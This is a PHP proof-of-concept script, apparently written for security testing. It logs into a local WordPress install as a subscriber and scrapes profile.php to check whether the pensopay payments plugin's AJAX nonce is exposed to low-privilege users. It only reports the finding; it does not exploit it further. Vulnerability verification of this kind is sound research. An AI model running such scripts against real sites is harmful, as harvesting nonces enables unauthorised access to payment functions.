<?php
// Login as subscriber and check if pensopay nonce is exposed
$ch = curl_init();

// Step 1: Get login cookies
curl_setopt($ch, CURLOPT_URL, 'http://localhost:8080/wp-login.php');
curl_setopt($ch, CURLOPT_POST, true);
curl_setopt($ch, CURLOPT_POSTFIELDS, 'log=rt_sub&pwd=rt_sub_pass&wp-submit=Log+In&redirect_to=%2Fwp-admin%2Fprofile.php');
curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
curl_setopt($ch, CURLOPT_HEADER, true);
curl_setopt($ch, CURLOPT_FOLLOWLOCATION, false);
curl_setopt($ch, CURLOPT_COOKIEJAR, '/tmp/pensopay_test.txt');

$response = curl_exec($ch);
$httpCode = curl_getinfo($ch, CURLINFO_HTTP_CODE);
echo "Login response code: $httpCode\n";

// Step 2: Access profile.php as subscriber to get nonce
curl_setopt($ch, CURLOPT_URL, 'http://localhost:8080/wp-admin/profile.php');
curl_setopt($ch, CURLOPT_POST, false);
curl_setopt($ch, CURLOPT_HEADER, false);
curl_setopt($ch, CURLOPT_FOLLOWLOCATION, true);
curl_setopt($ch, CURLOPT_COOKIEFILE, '/tmp/pensopay_test.txt');

$profilePage = curl_exec($ch);

// Check if pensopay nonce is in the page
if (preg_match('/pensopay_payments_v2_ajax_action["\s:]+["\']([a-f0-9]+)/', $profilePage, $matches)) {
    echo "NONCE FOUND on profile.php: " . $matches[1] . "\n";
    echo "VULNERABILITY CONFIRMED: Subscriber can obtain pensopay nonce\n";
} else {
    echo "Nonce NOT found on profile.php\n";
    // Check if pensopayBackend is present at all
    if (strpos($profilePage, 'pensopayBackend') !== false) {
        echo "pensopayBackend JS object IS present\n";
        preg_match('/pensopayBackend\s*=\s*(\{[^;]+\})/', $profilePage, $m);
        if ($m) echo "Content: " . substr($m[1], 0, 300) . "\n";
    } else {
        echo "pensopayBackend NOT found on page\n";
    }
}

curl_close($ch);
unlink('/tmp/pensopay_test.txt');
